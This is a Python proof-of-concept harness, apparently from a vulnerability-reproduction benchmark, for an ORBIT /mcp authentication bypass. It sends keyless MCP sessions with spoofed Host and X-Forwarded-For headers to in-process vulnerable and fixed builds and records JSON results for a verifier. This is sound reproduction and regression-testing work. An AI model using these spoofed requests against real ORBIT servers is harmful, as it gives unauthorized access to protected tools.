#!/usr/bin/env python3
"""CVE-2026-152634 / GHSA-4jqg-h6hg-7wgv: ORBIT /mcp authentication bypass.

Probes the real ORBIT middleware pair:

  vendor/orbit-v2.23.0  ORBIT v2.23.0 (vulnerable, b6fdff02b76c)
  vendor/orbit-v2.23.1  ORBIT v2.23.1 (fixed,      61e6b966430c = fix 5fe85bc7)

Both runs build the same application the way server/inference_server.py does:
the real `MiddlewareConfigurator.configure_middleware()` adds the real
`MCPHostValidationMiddleware`, then `FastMCP.from_fastapi(app)` is mounted at
"/" and serves /mcp.  The only difference between the two runs is the vendored
ORBIT source.  The client peer address is supplied through Starlette's
TestClient `client=` argument, the same technique ORBIT's own regression tests
use for GHSA-4jqg-h6hg-7wgv (server/tests/test_server/test_mcp_mount.py).

The traffic is a streamable-HTTP MCP session with no credentials, the way a
remote attacker would speak to /mcp.  Every observation is normalized (session
ids, timings and log noise are dropped) so the verifier can hash it.

Modes:
  poc.py --json              parent: run both implementations, print JSON
  poc.py --impl <name>       child:  probe a single vendored implementation
"""

from __future__ import annotations

import argparse
import json
import logging
import os
import subprocess
import sys
from pathlib import Path

from fastapi import Depends, FastAPI, HTTPException, Request
from fastmcp import FastMCP

PKG = Path(__file__).resolve().parent
VENDOR = PKG / "vendor"

IMPLS = {
    "vulnerable": {"dir": "orbit-v2.23.0", "version": "v2.23.0"},
    "fixed": {"dir": "orbit-v2.23.1", "version": "v2.23.1"},
}

API_KEY = "orbit-test-key"
LOOPBACK_PEER = ("127.0.0.1", 5555)
REMOTE_PEER = ("203.0.113.7", 5555)  # TEST-NET-3, not a loopback address
ALLOWED_NETWORK = "203.0.113.0/24"

MCP_HEADERS = {"Accept": "application/json, text/event-stream", "Host": "localhost"}
INITIALIZE = {
    "jsonrpc": "2.0",
    "id": 1,
    "method": "initialize",
    "params": {
        "protocolVersion": "2025-06-18",
        "capabilities": {},
        "clientInfo": {"name": "vulnz-probe", "version": "1"},
    },
}


def base_config() -> dict:
    """Minimal ORBIT configuration for the middleware stack under test."""
    return {
        "security": {
            "cors": {"allowed_origins": ["*"]},
            "headers": {"enabled": True},
            "rate_limiting": {"enabled": False, "trust_proxy_headers": False, "trusted_proxies": []},
            "admin_rate_limiting": {"enabled": False},
            "throttling": {"enabled": False},
        },
        "performance": {"compression": {"enabled": True}, "etag_caching": {"enabled": True}},
        "internal_services": {"cache": {"enabled": False}},
        "api_keys": {"enabled": True},
        "general": {},
    }


def build_app(config: dict):
    """Build the ORBIT-shaped app: real middleware stack + real FastMCP mount."""
    from contextlib import asynccontextmanager

    from config.middleware_configurator import MiddlewareConfigurator

    holder: dict = {}

    @asynccontextmanager
    async def lifespan(app):
        # server/inference_server.py chains the mounted MCP app's lifespan so
        # the StreamableHTTP session manager task group is initialized.
        async with holder["mcp_app"].lifespan(app):
            yield

    app = FastAPI(title="ORBIT", version="probe", lifespan=lifespan)
    app.state.config = config
    MiddlewareConfigurator.configure_middleware(app, config, logging.getLogger("orbit"))

    async def get_api_key(request: Request):
        """Mirror of ORBIT's routes_configurator._create_api_key_validator.

        With API keys disabled ORBIT serves the default collection; otherwise a
        valid X-API-Key is required.
        """
        if not config.get("api_keys", {}).get("enabled", True):
            return "default", None
        key = request.headers.get("x-api-key") or ""
        if key != API_KEY:
            raise HTTPException(status_code=401, detail="Invalid or missing API key")
        return "default", None

    @app.post("/v1/chat", operation_id="chat")
    async def chat(message: str, _key=Depends(get_api_key)) -> dict:
        return {"reply": f"echo: {message}"}

    @app.get("/health", operation_id="health")
    async def health() -> dict:
        return {"status": "ok"}

    # Same wiring as server/inference_server.py: http_app() already serves at
    # "/mcp", so it is mounted at "/".
    mcp_server = FastMCP.from_fastapi(app, name="ORBIT")
    holder["mcp_app"] = mcp_server.http_app(path="/mcp")
    app.mount("/", holder["mcp_app"])
    return app, mcp_server


def _rpc_body(response) -> dict | None:
    """Return the JSON-RPC object from a JSON or SSE response."""
    text = response.text or ""
    ctype = response.headers.get("content-type", "")
    if "text/event-stream" in ctype:
        payloads = [line[len("data: "):] for line in text.splitlines() if line.startswith("data: ")]
        if not payloads:
            return None
        text = payloads[-1]
    try:
        return json.loads(text)
    except ValueError:
        return None


def _tool_text(response) -> str | None:
    body = _rpc_body(response)
    if not body or "result" not in body:
        return None
    content = body["result"].get("content") or []
    if not content:
        return None
    return content[0].get("text")


def _mcp_session(client, headers: dict) -> dict:
    """Initialize an MCP session and exercise tools, as an attacker would."""
    out: dict = {}
    response = client.post("/mcp", json=INITIALIZE, headers=headers)
    out["initialize_status"] = response.status_code
    out["initialize_body"] = (response.text or "")[:120].strip() if response.status_code != 200 else ""
    if response.status_code != 200:
        out["session"] = "rejected"
        return out

    out["session"] = "established"
    session_id = response.headers.get("mcp-session-id")
    out["session_id_issued"] = bool(session_id)
    h = dict(headers)
    if session_id:
        h["mcp-session-id"] = session_id
    client.post("/mcp", json={"jsonrpc": "2.0", "method": "notifications/initialized"}, headers=h)

    response = client.post("/mcp", json={"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}}, headers=h)
    out["tools_list_status"] = response.status_code
    body = _rpc_body(response) or {}
    tools = (body.get("result") or {}).get("tools") or []
    out["tools_exposed"] = sorted(t["name"] for t in tools)

    response = client.post(
        "/mcp",
        json={"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "health", "arguments": {}}},
        headers=h,
    )
    out["tool_health_status"] = response.status_code
    health_text = _tool_text(response)
    try:
        out["tool_health_result"] = json.loads(health_text) if health_text else None
    except ValueError:
        out["tool_health_result"] = health_text

    response = client.post(
        "/mcp",
        json={"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "chat", "arguments": {"message": "hi"}}},
        headers=h,
    )
    out["tool_chat_status"] = response.status_code
    chat_text = _tool_text(response) or ""
    if chat_text.startswith("Error calling tool 'chat': HTTP error 401"):
        out["tool_chat_result"] = "route_rejected_401"
    elif "echo: hi" in chat_text:
        out["tool_chat_result"] = "echo: hi"
    else:
        out["tool_chat_result"] = chat_text[:120] or None
    return out


def probe_impl(name: str) -> dict:
    """Run every scenario against one vendored ORBIT implementation."""
    spec = IMPLS[name]
    impl_dir = VENDOR / spec["dir"]
    if not impl_dir.is_dir():
        raise SystemExit(f"missing vendored implementation: {impl_dir}")
    sys.path.insert(0, str(impl_dir))

    from starlette.testclient import TestClient

    observations: dict = {"version": spec["version"], "scenarios": {}}

    def scene(label: str, peer, config: dict, headers: dict, direct: bool = False):
        app, _mcp = build_app(config)
        with TestClient(app, client=peer) as client:
            result = _mcp_session(client, headers)
            if direct:
                r = client.post("/v1/chat", params={"message": "hi"})
                result["direct_chat_no_key_status"] = r.status_code
                r = client.post("/v1/chat", params={"message": "hi"}, headers={"x-api-key": API_KEY})
                result["direct_chat_with_key_status"] = r.status_code
                result["direct_chat_with_key_body"] = (r.text or "")[:80].strip()
        observations["scenarios"][label] = result

    # The three scenarios the CVE is about: an off-host caller reaches /mcp.
    scene("remote_spoofed_host", REMOTE_PEER, base_config(), MCP_HEADERS, direct=True)
    scene("remote_nonspoofed_host", REMOTE_PEER, base_config(), {"Accept": "application/json, text/event-stream", "Host": "orbit.attacker.example"})
    scene("remote_forwarded_for_spoof", REMOTE_PEER, base_config(), dict(MCP_HEADERS, **{"X-Forwarded-For": "127.0.0.1"}))

    # Local MCP clients must keep working after the fix.
    scene("loopback_client", LOOPBACK_PEER, base_config(), MCP_HEADERS)

    # Documented opt-in: security.mcp.allowed_client_networks.
    cfg = base_config()
    cfg["security"]["mcp"] = {"allowed_client_networks": [ALLOWED_NETWORK]}
    scene("remote_in_allowed_network", REMOTE_PEER, cfg, MCP_HEADERS)

    # ORBIT with API keys disabled (api_keys.enabled=false): the chat route is
    # served as the default collection, so an MCP tool call drives it.
    cfg = base_config()
    cfg["api_keys"] = {"enabled": False}
    scene("remote_api_keys_disabled_chat", REMOTE_PEER, cfg, MCP_HEADERS)

    return observations


def run_parent(as_json: bool) -> int:
    results = {}
    for name in ("vulnerable", "fixed"):
        proc = subprocess.run(
            [sys.executable, str(Path(__file__).resolve()), "--impl", name],
            capture_output=True,
            text=True,
            timeout=300,
            env=dict(os.environ, PYTHONPATH=""),
        )
        if proc.returncode != 0:
            sys.stderr.write(proc.stderr)
            raise SystemExit(f"{name} probe failed with rc={proc.returncode}")
        results[name] = json.loads(proc.stdout)
        if not as_json:
            print(f"=== ORBIT {IMPLS[name]['version']} ({name}) ===")
            print(json.dumps(results[name], indent=2, sort_keys=True))

    payload = {
        "poc_id": "vulnz-5798",
        "cve": "CVE-2026-152634",
        "ghsa": "GHSA-4jqg-h6hg-7wgv",
        "fastmcp_version": __import__("importlib.metadata", fromlist=["version"]).version("fastmcp"),
        "vulnerable": results["vulnerable"],
        "fixed": results["fixed"],
    }
    print("===JSON===")
    print(json.dumps(payload, indent=2, sort_keys=True))
    return 0


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--impl", choices=sorted(IMPLS))
    parser.add_argument("--json", action="store_true")
    args = parser.parse_args()

    logging.getLogger("httpx2").setLevel(logging.WARNING)
    logging.getLogger("httpx").setLevel(logging.WARNING)
    logging.getLogger("mcp").setLevel(logging.WARNING)
    logging.getLogger("fastmcp").setLevel(logging.WARNING)
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")

    if args.impl:
        print(json.dumps(probe_impl(args.impl), indent=2, sort_keys=True))
        return 0
    return run_parent(args.json)


if __name__ == "__main__":
    raise SystemExit(main())
